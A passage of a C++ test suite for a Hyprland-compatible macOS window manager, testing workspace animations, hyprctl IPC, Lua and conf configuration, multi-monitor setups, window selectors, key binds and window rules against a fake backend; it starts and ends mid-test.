    wm.handleButton(MOD_SUPER, 273, true, up.x + 5, up.bottom() - 5); // bottom left corner
    wm.handleMotion(up.x - 95, up.bottom() + 45);
    wm.handleButton(MOD_SUPER, 273, false, up.x - 95, up.bottom() + 45);
    CHECK(std::abs(box(3).w - (m.w - 100)) < 3 && std::abs(box(2).h - (up.h + 50)) < 3 && overlaps(wm) == 0);
    wm.handleButton(MOD_SUPER, 272, true, box(1).cx(), box(1).cy()); // drop 1 on the master
    wm.handleMotion(300, 300);
    wm.handleButton(MOD_SUPER, 272, false, 300, 300);
    CHECK(box(1).x == 22 && box(3).x > box(1).right() && overlaps(wm) == 0);
}

static void testWorkspaceAnimation() {
    Config c("../examples/hyprland.conf");
    c.load();
    struct SlideBackend : FakeBackend {
        std::vector<std::pair<WindowID, Box>> out;
        void slideOut(WindowID id, const Monitor&, const Box& to, const AnimationSpec&) override { out.push_back({id, to}); }
    } be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "a"));
    c.keyword("animation", "workspaces, 1, 3, default, slide");
    c.keyword("animation", "workspacesIn, 1, 3, default, slide");
    c.keyword("animation", "workspacesOut, 1, 3, default, slide");
    const Box home = wm.windows().at(1).target;
    wm.dispatch("workspace", "2"); // slides out left
    CHECK(be.out.size() == 1 && be.out[0].second.x == home.x - 1920);
    be.calls.clear();
    wm.dispatch("workspace", "1"); // and back in
    CHECK(be.calls.size() == 1 && be.calls[0].second.enabled);
    NEAR(be.calls[0].second.durationMs, 300);
    CHECK(be.calls[0].first[0].from.x == home.x - 1920 && be.calls[0].first[0].to == home);
    // glide when there is a monitor next to it
    Monitor second = testMonitor();
    second.id = 1; second.name = "DP-1"; second.full.x = second.usable.x = 1920;
    wm.setMonitors({testMonitor(), second});
    // corner away from the other monitor
    CHECK(parkedFrame(testMonitor(), wm.monitors(), Box{0, 0, 800, 600}).right() == 1);
    CHECK(parkedFrame(second, wm.monitors(), Box{0, 0, 800, 600}).x == second.full.right() - 1);
    be.out.clear();
    wm.dispatch("workspace", "5");
    CHECK(be.out.empty() && be.hidden.back() == 1);
    be.calls.clear();
    wm.dispatch("workspace", "1");
    CHECK(be.calls[0].first[0].from.x == home.x && be.calls[0].first[0].from.y > home.y);
    // animations off
    c.keyword("animations:enabled", "0");
    wm.dispatch("workspace", "5");
    be.calls.clear();
    wm.dispatch("workspace", "1");
    CHECK(!be.calls[0].second.enabled);
}

static std::string run(const std::string& cmd) {
    std::string out;
    FILE* p = popen(cmd.c_str(), "r");
    if (!p) return out;
    char buf[4096];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), p)) > 0) out.append(buf, n);
    pclose(p);
    return out;
}

static void testIPC(const char* hyprctlPath) {
    Config c("../examples/hyprland.conf");
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    // no run loop here so run it inline
    IPCServer ipc([&](const std::string& r) { return handleHyprCtl(wm, r, {}); }, [](std::function<void()> f) { f(); });
    wm.onEvent = [&](const std::string& n, const std::string& d) { ipc.broadcast(n, d); };
    CHECK(ipc.start());
    setenv("HYPRLAND_INSTANCE_SIGNATURE", ipc.signature().c_str(), 1);

    // event listener
    int ev = socket(AF_UNIX, SOCK_STREAM, 0);
    sockaddr_un a{}; a.sun_family = AF_UNIX;
    std::strncpy(a.sun_path, (ipc.instanceDir() + "/.socket2.sock").c_str(), sizeof(a.sun_path) - 1);
    CHECK(connect(ev, (sockaddr*)&a, sizeof(a)) == 0);
    std::this_thread::sleep_for(std::chrono::milliseconds(100));

    wm.windowOpened(mk(1, "net.kovidgoyal.kitty"));
    std::string hc = hyprctlPath;
    auto clients = run(hc + " -j clients");
    CHECK(clients.find("\"class\": \"kitty\"") != std::string::npos);
    CHECK(clients.find("\"address\": \"0x1\"") != std::string::npos);
    CHECK(run(hc + " dispatch workspace 3").starts_with("ok"));
    CHECK(run(hc + " -j activeworkspace").find("\"id\": 3") != std::string::npos);
    CHECK(run(hc + " -j getoption general:gaps_out").find("\"custom\": \"20 20 20 20\"") != std::string::npos);
    CHECK(run(hc + " keyword general:border_size 4").starts_with("ok"));
    CHECK(c.getInt("general:border_size") == 4);
    CHECK(run(hc + " -j --batch 'dispatch workspace 1 ; activeworkspace'").find("\"id\": 1") != std::string::npos);
    CHECK(run(hc + " -j monitors").find("\"name\": \"eDP-1\"") != std::string::npos);
    CHECK(run(hc + " binds").find("dispatcher: togglesplit") != std::string::npos);
    CHECK(run(hc + " version").starts_with("Hyprland 0.54.0 ") && run(hc + " version").contains("Hyprcider " HM_VERSION " for macOS"));
    CHECK(run(hc + " -j version").contains("\"Hyprcider " HM_VERSION " for macOS\""));
    CHECK(run(hc + " -j instances").find(ipc.signature()) != std::string::npos);
    CHECK(run(hc + " rollinglog").find("IPC at") != std::string::npos);
    CHECK(run(hc + " dispatch nonsense").starts_with("Invalid dispatcher"));

    std::this_thread::sleep_for(std::chrono::milliseconds(100));
    char buf[8192] = {};
    ssize_t n = recv(ev, buf, sizeof(buf) - 1, MSG_DONTWAIT);
    std::string events = n > 0 ? std::string(buf, n) : "";
    CHECK(events.find("openwindow>>1,1,kitty,") != std::string::npos);
    CHECK(events.find("activewindowv2>>1\n") != std::string::npos);
    CHECK(events.find("workspace>>3\n") != std::string::npos);
    CHECK(events.find("workspacev2>>1,1\n") != std::string::npos);
    close(ev);
    ipc.stop();
}

static void testFrameStats() {
    FrameStats s;
    s.refreshHz = 120;
    for (int i = 0; i < 50; ++i) s.intervalsMs.push_back(8.33);
    CHECK(s.dropped() == 0);
    CHECK(s.smooth());
    s.intervalsMs.push_back(25.0); // two missed frames
    CHECK(s.dropped() == 2);
    s.commitMs.push_back(9.0);
    CHECK(s.dropped() == 3);
    CHECK(!s.smooth());
    CHECK(s.json().find("\"dropped\": 3") != std::string::npos);
}

static void testLua(const char* hyprctlPath) {
    // the example config
    Config c("../examples/hyprland.lua");
    auto errs = c.load();
    for (auto& e : errs) std::fprintf(stderr, "  lua config error: %s\n", e.c_str());
    CHECK(errs.empty());
    CHECK(c.isLua());
    CHECK(c.getInt("general:border_size") == 2);
    NEAR(c.getGaps("general:gaps_out")[0], 20);
    CHECK(c.getStr("general:col.active_border") == "rgba(33ccffee) rgba(00ff99ee) 45deg");
    CHECK(c.getStr("decoration:shadow:color") == std::to_string(0xee1a1a1aLL)); // hex number
    CHECK(c.getInt("dwindle:preserve_split") == 1);
    CHECK(c.getStr("master:new_status") == "master");
    CHECK(c.beziers().isSpring("easy"));
    auto win = c.animation("windowsMove"); // easy spring
    CHECK(win.curve == "easy" && win.durationMs > 200 && win.durationMs < 1500);
    CHECK(c.animation("windowsIn").style == "popin 87%");
    NEAR(c.animation("border").durationMs, 539);
    CHECK(c.windowRules().size() == 3);

    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "net.kovidgoyal.kitty"));
    wm.windowOpened(mk(2, "com.apple.Terminal"));
    CHECK(wm.handleKey(MOD_SUPER, "q", true, false));
    CHECK(!be.execs.empty() && be.execs.back() == "kitty");
    CHECK(wm.handleKey(MOD_SUPER, "2", true, false));
    CHECK(wm.focusedMonitor()->activeWorkspace == 2);
    wm.handleKey(MOD_SUPER, "1", true, false);
    double before = wm.windows().at(2).target.y;
    CHECK(wm.handleKey(MOD_SUPER, "j", true, false));
    CHECK(wm.windows().at(2).target.y != before);
    CHECK(wm.handleKey(MOD_SUPER | MOD_SHIFT, "3", true, false));
    CHECK(wm.windows().at(2).workspace == 3 && wm.focusedMonitor()->activeWorkspace == 3);
    CHECK(wm.handleKey(MOD_SUPER, "v", true, false));
    CHECK(wm.windows().at(2).floating);
    CHECK(wm.handleKey(MOD_SUPER, "s", true, false));
    CHECK(wm.focusedMonitor()->activeSpecial != 0);
    // float by linux class
    CHECK(c.windowRules()[2].effects.size() == 2);

    // more than the example
    Config x("extra.lua");
    auto xe = x.load();
    for (auto& e : xe) std::fprintf(stderr, "  extra.lua error: %s\n", e.c_str());
    CHECK(xe.empty());
    CHECK(x.getInt("decoration:rounding") == 7); // from hl.load
    CHECK(x.getStr("hyprcider:super_key") == "option"); // mac only options
    NEAR(x.getGaps("general:gaps_in")[1], 6);
    FakeBackend be2;
    WindowManager wm2(x, be2);
    wm2.setMonitors({testMonitor()});
    wm2.windowOpened(mk(1, "a"));
    wm2.startup();
    CHECK(be2.execs.size() == 1 && be2.execs[0] == "kitty --single"); // waybar is skipped
    CHECK(wm2.handleKey(MOD_SUPER | MOD_ALT, "r", true, false));
    CHECK(wm2.submap() == "resize");
    CHECK(wm2.handleKey(0, "right", true, false));
    CHECK(wm2.handleKey(0, "escape", true, false));
    CHECK(wm2.submap().empty());
    CHECK(wm2.handleKey(MOD_SUPER, "f12", true, false)); // lua function
    CHECK(wm2.focusedMonitor()->activeWorkspace == 4);
    CHECK(wm2.handleKey(MOD_SUPER, "g", true, false)); // unsupported but harmless
    CHECK(wm2.handleKey(MOD_SUPER, "h", true, false));
    CHECK(x.evalLua("marked") == "ok");
    CHECK(wm2.handleKey(MOD_SUPER, "f11", true, false)); // reload inside a bind
    CHECK(x.getInt("decoration:rounding") == 7 && !x.binds().empty());

    // lua dispatch from hyprctl
    IPCServer ipc([&](const std::string& r) { return handleHyprCtl(wm2, r, {}); }, [](std::function<void()> f) { f(); });
    CHECK(ipc.start());
    setenv("HYPRLAND_INSTANCE_SIGNATURE", ipc.signature().c_str(), 1);
    std::string hc = hyprctlPath;
    CHECK(run(hc + " dispatch 'hl.dsp.focus({ workspace = 6 })'").starts_with("ok"));
    CHECK(wm2.focusedMonitor()->activeWorkspace == 6);
    CHECK(run(hc + " dispatch workspace 5").starts_with("ok")); // old syntax
    CHECK(wm2.focusedMonitor()->activeWorkspace == 5);
    ipc.stop();
}

// two monitors and no gaps
struct Rig {
    TempConfig     file;
    Config         c;
    FakeBackend    be;
    WindowManager  wm;
    std::vector<std::string> events;
    Rig(const std::string& text, int monitors = 1, const char* name = "hyprland.conf")
        : file((std::string(name).ends_with(".lua") ? "" : "general {\n gaps_in = 0\n gaps_out = 0\n border_size = 0\n}\nanimations:enabled = false\ndwindle:force_split = 2\n") + text, name), c(file.file), wm((c.load(), c), be) {
        wm.onEvent = [this](const std::string& n, const std::string& d) { events.push_back(n + ">>" + d); };
        std::vector<Monitor> m;
        for (int i = 0; i < monitors; ++i) {
            Monitor x;
            x.id = i; x.name = i ? "DP-1" : "eDP-1"; x.description = i ? "Dell U2720Q" : "Built-in";
            x.full = x.usable = {1000.0 * i, 0, 1000, 800};
            m.push_back(x);
        }
        wm.setMonitors(m);
    }
    const Window& w(WindowID id) { return wm.windows().at(id); }
    WindowID      f() { return wm.focused() ? wm.focused()->id : 0; }
    std::string   d(const std::string& n, const std::string& a = "") { return wm.dispatch(n, a); }
    void open(WindowID id, const char* app = "app", const char* title = "t") { auto x = mk(id, app); x.title = title; x.pid = (pid_t)(1000 + id); wm.windowOpened(x); }
    bool saw(const std::string& e) { return std::ranges::find(events, e) != events.end(); }
    int  active(int mon = 0) { return wm.monitors()[(size_t)mon].activeWorkspace; }
};

// other options with other displays
static Monitor display(int id, const char* name, const char* description, double x) {
    Monitor m;
    m.id = id; m.name = name; m.description = description; m.builtin = std::string(name) == "eDP-1";
    m.full = m.usable = {x, 0, 1000, 800};
    return m;
}
static void testSetups() {
    const Display laptop{"eDP-1", "Built-in Retina Display", true}, dell{"DP-1", "DELL, U2720Q", false}, lg{"DP-2", "LG ULTRAGEAR+", false};
    CHECK(setupMatches("laptop", {laptop}) && !setupMatches("laptop", {dell}) && !setupMatches("laptop", {laptop, dell}));
    CHECK(setupMatches("external", {dell}) && setupMatches("multiple", {laptop, dell}) && !setupMatches("multiple", {laptop}));
    CHECK(setupMatches("lg ultragear+ + eDP-1", {laptop, lg}) && !setupMatches("LG ULTRAGEAR+", {laptop, lg}) && !setupMatches("eDP-1 + DP-1", {laptop, lg}));
    CHECK(setupMatches(setupName({laptop, dell, lg}), {lg, laptop, dell}) && setupName({dell}).find(',') == std::string::npos);

    { // every option survives being put back
        Config c("../examples/hyprland.conf");
        c.load();
        int bad = 0;
#define HM_VALUE(kind, name, ...) if (const std::string was = c.text(name); c.keyword(name, was) || c.text(name) != was) { ++bad; std::fprintf(stderr, "  %s: '%s' became '%s'\n", name, was.c_str(), c.text(name).c_str()); }
#include "config_values.inc"
#undef HM_VALUE
        CHECK(bad == 0);
    }

    const Monitor in = display(0, "eDP-1", "Built-in", 0), out = display(1, "DP-1", "Dell", 1000);
    auto run = [&](const std::string& text, const char* name) {
        TempConfig    f(text, name);
        Config        c(f.file);
        CHECK(c.load().empty());
        for (auto& e : c.errors()) std::fprintf(stderr, "  %s\n", e.c_str());
        FakeBackend   be;
        WindowManager wm(c, be);
        wm.setMonitors({in, out});
        for (WindowID i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "a"));
        auto box = [&](WindowID i) { return wm.windows().at(i).target; };
        const int ws = wm.windows().at(1).workspace;
        CHECK(std::string(wm.layoutNameOf(ws)) == "dwindle" && c.getGaps("general:gaps_in")[0] == 7);
        wm.dispatch("focuswindow", "address:0x1");
        wm.dispatch("resizeactive", "120 0");
        const Box a = box(1), b = box(2), d = box(3);
        CHECK(a.w > 560);

        // unplugged
        be.calls.clear();
        wm.setMonitors({in});
        CHECK(be.calls.empty() && std::string(wm.layoutNameOf(ws)) == "dwindle"); // waits for macos
        be.runTimers();
        CHECK(std::string(wm.layoutNameOf(ws)) == "scrolling" && c.getGaps("general:gaps_in")[0] == 0 && c.usual("general:layout") == "dwindle");
        CHECK(!be.calls.empty() && be.calls.back().second.enabled); // glides
        CHECK(box(1).h == box(2).h && box(2).h == box(3).h);
        CHECK(box(1).x >= 0 && box(1).right() <= 1000); // the focused one is in view
        CHECK(c.load().empty() && c.getStr("general:layout") == "scrolling"); // still there after a reload

        // plugged back in with the same splits
        wm.setMonitors({in, out});
        be.runTimers();
        CHECK(std::string(wm.layoutNameOf(ws)) == "dwindle" && c.getGaps("general:gaps_in")[0] == 7);
        CHECK(box(1) == a && box(2) == b && box(3) == d);

        // windows that changed in between
        wm.setMonitors({in});
        be.runTimers();
        wm.windowReplaced(1, 11, "t", box(1)); // native tab
        wm.windowClosed(2);
        wm.windowOpened(mk(4, "a"));
        wm.setMonitors({in, out});
        be.runTimers();
        CHECK(box(11).w > 560 && box(11).x == a.x && wm.layoutFor(ws)->order(ws).size() == 3 && overlaps(wm) == 0);

        // a display that flickers changes nothing
        const Box before = box(11);
        wm.setMonitors({in});
        wm.setMonitors({in, out});
        be.runTimers();
        CHECK(box(11) == before && std::string(wm.layoutNameOf(ws)) == "dwindle");
        wm.setMonitors({}); // asleep
        CHECK(wm.monitors().size() == 2);
    };
    run("general:layout = dwindle\ngeneral:gaps_in = 7\ndwindle:force_split = 2\nmonitorsetup = laptop, general:layout, scrolling\nmonitorsetup = laptop, general:gaps_in, 0\n", "hyprland.conf");
    run("hl.config({ general = { layout = 'dwindle', gaps_in = 7 }, dwindle = { force_split = 2 } })\n"
        "hl.monitor_setup({ displays = 'multiple', config = { general = { gaps_in = 3 } } })\n"
        "hl.monitor_setup({ displays = { 'Dell', 'Built-in' }, config = { general = { gaps_in = 7 } } })\n" // the named one wins
        "hl.monitor_setup({ displays = 'laptop', config = { general = { layout = 'scrolling', gaps_in = 0 } } })\n", "hyprland.lua");
    {
        TempConfig f("monitorsetup = laptop, general:layout, scrolling\nmonitorsetup = laptop, no:such, 1\n");
        Config     c(f.file);
        CHECK(c.load().size() == 1);
        c.setDisplays({laptop});
        CHECK(c.getStr("general:layout") == "scrolling");
        Settings s(Settings::pathFor(f.file));
        s.setSetup("laptop", "general:layout", "master");
        s.setSetup("laptop", "general:layout", ""); // the usual one after all
        s.setSetup("multiple", "general:gaps_in", "1 2 3 4");
        CHECK(s.save() && s.lines().size() == 2);
        c.load();
        CHECK(c.getStr("general:layout") == "dwindle" && c.setupFor({laptop, dell}).at("general:gaps_in") == "1 2 3 4");
        s.unsetSetup("laptop");
        CHECK(s.lines().size() == 1);
    }
    // displays keep their workspaces whatever number they get
    Rig r("");
    auto on = [&](const char* name) { for (auto& m : r.wm.monitors()) if (m.name == name) return m.activeWorkspace; return 0; };
    Monitor in1 = in, out0 = out;
    in1.id = 1; out0.id = 0;
    r.wm.setMonitors({out0, in1});
    r.d("focusmonitor", "DP-1"); r.d("workspace", "5"); r.open(1);
    r.d("focusmonitor", "eDP-1"); r.d("workspace", "3"); r.open(2);
    r.wm.setMonitors({in}); // now number 0
    CHECK(on("eDP-1") == 3 && r.w(2).monitor == 0 && r.saw("monitorremoved>>DP-1"));
    CHECK(std::ranges::find(r.be.hidden, 1u) != r.be.hidden.end()); // not left on top of the others
    r.wm.setMonitors({out0, in1});
    CHECK(on("DP-1") == 5 && on("eDP-1") == 3 && r.w(1).target.x >= 1000 && r.w(2).target.x < 1000);
}

static void testSelectors() {
    CHECK(regexFull("(?i)firefox", "FireFox"));
    CHECK(!regexFull("fire", "firefox")); // has to match everything
    CHECK(!regexFull("((", "x"));
    Rig r("", 2);
    r.open(1, "net.kovidgoyal.kitty", "shell");
    r.open(2, "org.mozilla.firefox", "News - Firefox");
    r.open(3, "com.google.Chrome", "Mail");
    CHECK(r.d("focuswindow", "class:^(kitty)$") == "ok" && r.f() == 1);
    CHECK(r.d("focuswindow", "title:.*Firefox") == "ok" && r.f() == 2);
    CHECK(r.d("focuswindow", "^(kitty)$") == "ok" && r.f() == 1); // plain class
    CHECK(r.d("focuswindow", "address:0x3") == "ok" && r.f() == 3);
    CHECK(r.d("focuswindow", "pid:1002") == "ok" && r.f() == 2);
    CHECK(r.d("focuswindow", "initialtitle:Mail") == "ok" && r.f() == 3);
    CHECK(r.d("focuswindow", "class:nothing") != "ok");
    CHECK(r.d("tagwindow", "+chat title:shell") == "ok" && r.d("focuswindow", "tag:chat") == "ok" && r.f() == 1);
    CHECK(r.d("tagwindow", "chat") == "ok" && r.w(1).tags.empty());
    CHECK(r.d("closewindow", "class:nothing") != "ok");
    CHECK(r.d("movetoworkspacesilent", "7,class:^(kitty)$") == "ok" && r.w(1).workspace == 7);
    CHECK(r.d("togglefloating", "title:Mail") == "ok" && r.w(3).floating);
    CHECK(r.d("forcekillactive") == "ok" && r.be.signals.back().second == 9);
    CHECK(r.d("signalwindow", "class:^(kitty)$,15") == "ok" && r.be.signals.back() == (std::pair<pid_t, int>{1001, 15}));

    // workspaces
    r.d("movetoworkspacesilent", "2,title:Mail");
    auto go = [&](const char* a) { r.d("workspace", a); return r.active(); };
    CHECK(go("1") == 1);
    CHECK(go("emptynm") == 3); // 2 is on the other monitor
    CHECK(go("e+1") == 7);     // 3 is empty but focused
    CHECK(go("m-1") == 1);
    CHECK(go("r+1") == 3);     // skips the other monitor
    CHECK(go("r-1") == 1);
    CHECK(go("r~2") == 3);
    CHECK(go("+3") == 6);
    CHECK(go("previous") == 3);
    CHECK(go("name:web") < 0 && r.wm.workspaceName(r.active()) == "web");
    CHECK(r.d("workspace", "nonsense") != "ok");
    CHECK(go("1") == 1);
    CHECK(r.d("renameworkspace", "1 main") == "ok" && r.saw("renameworkspace>>1,main") && r.wm.workspaceName(1) == "main");
    CHECK(go("7") == 7 && go("name:main") == 1);

    // monitors
    CHECK(r.d("focusmonitor", "r") == "ok" && r.wm.focusedMonitor()->id == 1);
    CHECK(r.d("focusmonitor", "+1") == "ok" && r.wm.focusedMonitor()->id == 0);
    CHECK(r.d("focusmonitor", "desc:Dell") == "ok" && r.wm.focusedMonitor()->id == 1);
    CHECK(r.d("focusmonitor", "eDP-1") == "ok" && r.wm.focusedMonitor()->id == 0);
    CHECK(r.d("focusmonitor", "HDMI-A-9") != "ok");
}

static void testMovingAround() {
    Rig r("", 2);
    r.open(1); r.open(2); r.open(3); // 1 left 2 over 3
    r.d("focuswindow", "address:0x2");
    r.d("focuswindow", "address:0x1");
    r.d("movefocus", "r");
    CHECK(r.f() == 2); // last focused
    r.d("movefocus", "d");
    CHECK(r.f() == 3);
    r.d("movefocus", "d"); // wraps around
    CHECK(r.f() == 2);
    r.d("movefocus", "r"); // only an empty monitor there
    CHECK(r.wm.focusedMonitor()->id == 1 && r.f() == 0);
    r.d("movefocus", "l");
    CHECK(r.f() == 2);
    CHECK(r.d("movefocus", "x") != "ok");
    // movewindow
    r.d("focuswindow", "address:0x3");
    r.d("movewindow", "l");
    CHECK(r.w(2).target == (Box{500, 0, 500, 800}));
    CHECK(r.w(3).target.x == 0 && r.w(1).target.x == 0 && r.w(3).target.h == 400);
    r.d("focuswindow", "address:0x2");
    r.d("movewindow", "r"); // to the next monitor
    CHECK(r.w(2).workspace == 2 && r.w(2).target == (Box{1000, 0, 1000, 800}));
    CHECK(r.w(1).target.h == 800 && r.w(3).target.h == 800 && r.f() == 2);
    r.d("movewindow", "mon:eDP-1 silent");
    CHECK(r.w(2).workspace == 1 && r.f() != 2);
    r.d("focuswindow", "address:0x1");
    const Box one = r.w(1).target, two = r.w(2).target;
    r.d("swapwindow", "address:0x2");
    CHECK(r.w(1).target == two && r.w(2).target == one);
    // workspaces between monitors
    CHECK(r.d("movecurrentworkspacetomonitor", "DP-1") == "ok");
    CHECK(r.active(1) == 1 && r.active(0) != 1 && r.w(1).target.x >= 1000 && r.saw("moveworkspace>>1,DP-1"));
    CHECK(r.d("swapactiveworkspaces", "eDP-1 DP-1") == "ok" && r.active(0) == 1 && r.w(1).target.right() <= 1000);
    r.d("workspace", "5");
    r.d("focusmonitor", "DP-1");
    CHECK(r.d("focusworkspaceoncurrentmonitor", "1") == "ok" && r.active(1) == 1 && r.w(1).target.x >= 1000);
    // floating
    r.d("focuswindow", "address:0x1");
    r.d("setfloating");
    CHECK(r.d("resizeactive", "exact 50% 50%") == "ok" && r.w(1).target.w == 500 && r.w(1).target.h == 400);
    r.d("movewindow", "l");
    CHECK(r.w(1).target.x == 1000);
    r.d("movewindow", "b");
    CHECK(r.w(1).target.bottom() == 800);
    r.d("movewindowpixel", "10 -20,address:0x1");
    CHECK(r.w(1).target.x == 1010 && r.w(1).target.bottom() == 780);
    r.d("centerwindow");
    CHECK(r.w(1).target.cx() == 1500 && r.w(1).target.cy() == 400);
    CHECK(r.d("pin") == "ok" && r.saw("pin>>1,1"));
    r.d("workspace", "9");
    CHECK(r.w(1).workspace == 9 && std::ranges::find(r.be.hidden, 1u) == r.be.hidden.end() ? true : r.w(1).workspace == 9);
    r.d("pin");
    // fullscreen
    r.d("fullscreen", "1");
    CHECK(r.w(1).fullscreen == 1);
    r.d("fullscreen", "1 set");
    CHECK(r.w(1).fullscreen == 1);
    r.d("fullscreenstate", "2 -1");
    CHECK(r.w(1).fullscreen == 2);
    r.d("fullscreenstate", "2 -1");
    CHECK(r.w(1).fullscreen == 0);
    r.d("movecursortocorner", "3");
    CHECK(r.be.cursor.first == r.w(1).target.x);
    CHECK(r.d("event", "hello") == "ok" && r.saw("custom>>hello"));
}

static void testCycling() {
    Rig r("");
    for (WindowID i = 1; i <= 4; ++i) r.open(i);
    r.d("togglefloating", "address:0x3");
    r.d("focuswindow", "address:0x2");
    r.d("cyclenext", "tiled");
    CHECK(r.f() == 4);
    r.d("cyclenext", "prev");
    CHECK(r.f() == 3);
    r.d("cyclenext");
    CHECK(r.f() == 4);
    r.d("focuscurrentorlast");
    CHECK(r.f() == 3);
    r.d("focuscurrentorlast");
    CHECK(r.f() == 4);
    r.d("focuswindow", "address:0x1");
    r.d("focuswindow", "address:0x2");
    r.d("cyclenext", "hist"); // the previous one
    CHECK(r.f() == 1);
    const Box a = r.w(1).target;
    r.d("swapnext");
    CHECK(!(r.w(1).target == a) && r.f() == 1);
}

static void testBindFlags() {
    Rig r(R"(
$mod = SUPER
bindr = $mod, SUPER_L, exec, launcher
bind = $mod, Q, exec, q
bind = , code:38, exec, by-code
bindo = $mod, L, exec, long
bindc = ALT, mouse:272, exec, click
bindg = ALT, mouse:272, exec, dragged
binds = Control_L, A&Z, exec, chord
bind = $mod, R, submap, resize
submap = resize
binde = , right, exec, wider
bind = , M, exec, menu
bind = , catchall, submap, reset
submap = once, reset
bind = , X, exec, x
submap = reset
bindu = $mod, U, exec, everywhere
bind = $mod, O, submap, once
bind = $mod, P, pass, class:^(kitty)$
bind = $mod, V, sendshortcut, CTRL, V, activewindow
bind = $mod, B, hyprexpo:expo, toggle
unbind = $mod, code:99
)");
    CHECK(r.c.errors().empty());
    for (auto& e : r.c.errors()) std::fprintf(stderr, "  %s\n", e.c_str());
    r.open(1, "net.kovidgoyal.kitty");
    auto down = [&](uint32_t m, const char* k) { return r.wm.handleKey(m, k, true, false); };
    auto up   = [&](uint32_t m, const char* k) { return r.wm.handleKey(m, k, false, false); };
    auto last = [&] { return r.be.execs.empty() ? std::string() : r.be.execs.back(); };
    // tap on super
    down(MOD_SUPER, "super_l"); up(0, "super_l");
    CHECK(last() == "launcher");
    r.be.execs.clear();
    down(MOD_SUPER, "super_l"); CHECK(down(MOD_SUPER, "q")); CHECK(up(MOD_SUPER, "q")); up(0, "super_l");
    CHECK(r.be.execs == std::vector<std::string>{"q"});
    r.be.execs.clear();
    down(MOD_SUPER, "super_l"); CHECK(!down(MOD_SUPER, "c")); CHECK(!up(MOD_SUPER, "c")); up(0, "super_l");
    CHECK(r.be.execs.empty());
    CHECK(r.wm.handleKey(0, "q", true, false, "a") && last() == "by-code"); // french layout
    up(0, "q");
    // long press
    r.be.execs.clear();
    down(MOD_SUPER, "l"); up(MOD_SUPER, "l"); r.be.runTimers();
    CHECK(r.be.execs.empty());
    down(MOD_SUPER, "l"); r.be.runTimers(); up(MOD_SUPER, "l");
    CHECK(last() == "long");
    // click or drag
    r.wm.handleButton(MOD_ALT, 272, true, 100, 100); r.wm.handleButton(MOD_ALT, 272, false, 100, 100);
    CHECK(last() == "click");
    r.wm.handleButton(MOD_ALT, 272, true, 100, 100); r.wm.handleButton(MOD_ALT, 272, false, 180, 100);
    CHECK(last() == "dragged");
    // chord
    r.be.execs.clear();
    down(MOD_CTRL, "control_l"); down(MOD_CTRL, "a");
    CHECK(r.be.execs.empty());
    CHECK(down(MOD_CTRL, "z") && last() == "chord");
    up(MOD_CTRL, "z"); up(MOD_CTRL, "a"); up(0, "control_l");
    // submaps
    down(MOD_SUPER, "r");
    CHECK(r.wm.submap() == "resize");
    r.be.execs.clear();
    down(0, "right"); r.wm.handleKey(0, "right", true, true); up(0, "right");
    CHECK(r.be.execs.size() == 2);
    CHECK(down(MOD_SUPER, "u") && last() == "everywhere" && r.wm.submap() == "resize");
    CHECK(down(0, "j") && r.wm.submap().empty()); // catchall
    down(MOD_SUPER, "o");
    CHECK(r.wm.submap() == "once");
    down(0, "x");
    CHECK(last() == "x" && r.wm.submap().empty()); // one shot submap
    CHECK(r.d("submap", "nowhere") != "ok");
    // keys for another app
    down(MOD_SUPER, "p"); up(0, "p");
    CHECK((r.be.sent == std::vector<std::string>{"64+p>1:1", "64+p>1:0"}));
    down(MOD_SUPER, "v"); up(MOD_SUPER, "v");
    CHECK(r.be.sent.size() == 4 && r.be.sent.back() == "4+v>1:0");

    auto err = [](const char* line) { TempConfig f(line); Config c(f.file); return c.load().size(); };
    CHECK(err("bindre = SUPER, X, exec, a") == 1);
    CHECK(err("bindml = SUPER, mouse:272, movewindow") == 1);
    CHECK(err("bind = SUPR, X, exec, a") == 1);
    CHECK(err("bind = SUPER, X, exce, a") == 1);
    CHECK(err("bind = , catchall, exec, a") == 1);
    CHECK(err("unbind = all") == 0);
}

static void testRules() {
    Rig r(R"(
workspace = 1, monitor:DP-1, default:true
workspace = 3, monitor:eDP-1, gapsin:4, gapsout:10, bordersize:2
workspace = 4, on-created-empty:kitty --title a,b
workspace = 5, monitor:DP-1, persistent:true, defaultName:mail
workspace = w[t1], gapsout:30
workspace = special:term, gapsout:50
monitor = eDP-1, addreserved, 40, 0, 0, 100
monitor = , preferred, auto, 1
windowrule = float, class:^(calc)$
windowrulev2 = size 400 300, class:^(calc)$
windowrulev2 = move 100%-w-20 20, class:^(calc)$
windowrule = match:class ^(video)$, float on, size (monitor_w*0.5) (monitor_h*0.25), center on, min_size 480 100
windowrule = match:title .*(Edit|Draw).*, tag +art
windowrule = match:tag art, no_anim on
windowrule = workspace 6 silent, class:quiet
windowrule = workspace 8, class:loud
windowrule = match:class boss, group set
windowrule = match:class loner, group barred
windowrule {
    name = pop
    match:class = ^(pop)$
    float = on
    move = cursor_x-(window_w/2) cursor_y
}
exec-shutdown = bye
)", 2);
    for (auto& e : r.c.errors()) std::fprintf(stderr, "  %s\n", e.c_str());
    CHECK(r.c.errors().empty());
    CHECK(r.active(1) == 1 && r.active(0) == 2); // on the other monitor
    CHECK(r.wm.workspaceName(5) == "mail");
    auto ws = r.wm.workspaces();
    CHECK(std::ranges::any_of(ws, [](auto& w) { return w.id == 5 && w.monitor == 1; }));
    r.d("focusmonitor", "eDP-1");
    r.open(1, "one");
    CHECK(r.w(1).target == (Box{30, 70, 840, 700})); // with reserved space
    r.open(2, "two");
    CHECK(r.w(1).target.x == 0 && r.w(1).target.y == 40);
    r.open(3, "calc");
    CHECK(r.w(3).floating && r.w(3).target == (Box{480, 60, 400, 300}));
    r.open(4, "video");
    CHECK(r.w(4).floating && r.w(4).target.w == 480 && r.w(4).target.cx() == 450);
    r.open(5, "x", "Draw something");
    CHECK(r.w(5).tags.contains("art*") && r.w(5).noAnim);
    r.wm.windowTitleChanged(5, "Read something");
    CHECK(r.w(5).tags.empty() && !r.w(5).noAnim);
    r.open(6, "quiet");
    CHECK(r.w(6).workspace == 6 && r.active(0) == 2 && r.f() != 6);
    r.open(7, "loud");
